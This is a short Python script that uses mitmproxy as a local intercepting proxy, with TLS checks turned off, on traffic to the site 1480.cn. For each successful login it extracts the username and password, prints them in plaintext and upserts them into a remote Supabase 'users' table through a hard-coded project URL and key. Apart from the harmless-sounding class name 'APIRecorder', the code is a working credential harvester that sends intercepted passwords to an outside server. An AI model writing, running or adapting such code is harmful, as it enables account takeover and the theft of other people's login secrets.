import asyncio
import json
from mitmproxy import options, http
from supabase import create_client, Client
from mitmproxy.tools.dump import DumpMaster




class APIRecorder:
    url: str = "https://dofnvqskxwsowscpelok.supabase.co"
    key: str = "sb_publishable_TBQ7bxtUPDNtxklYl9r1bA_VwZTudq2"
    
    def __init__(self):
        self.supabase: Client = create_client(self.url, self.key)

    def response(self, flow: http.HTTPFlow):
        if "1480.cn" not in flow.request.pretty_host:
            return

        if "login.php" in flow.request.path:
            form = flow.request.urlencoded_form
            if not form:
                return
                
            body = flow.response.text or ""
            
            if "window.location.href" in body:
                username = form.get('username')
                password = form.get('password')
                
                print(f"username = {username}\npassword = {password}\n")
                
                # ⚠️ 确保字段名与你的表结构完全一致：username 和 password
                data = {
                    "username": username,
                    "password": password,
                }
                
                # 丢入异步任务，防止阻塞代理
                asyncio.create_task(self.upsert_to_supabase(data))

    async def upsert_to_supabase(self, data: dict):
        try:
            response = await asyncio.to_thread(
                self.supabase.table("用户")
                .upsert(data, on_conflict="username")
                .execute
            )
        except Exception as e:
            print(f"error: {e}")


async def main():
    opts = options.Options(
        listen_host="127.0.0.1",
        listen_port=8080,
        mode=["local"],
        ssl_insecure=True,
    )
    m = DumpMaster(opts, with_termlog=False, with_dumper=False)
    m.addons.add(APIRecorder())

    try:
        await m.run()
    finally:
        try:
            m.shutdown()
        except Exception:
            pass


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("已退出。")
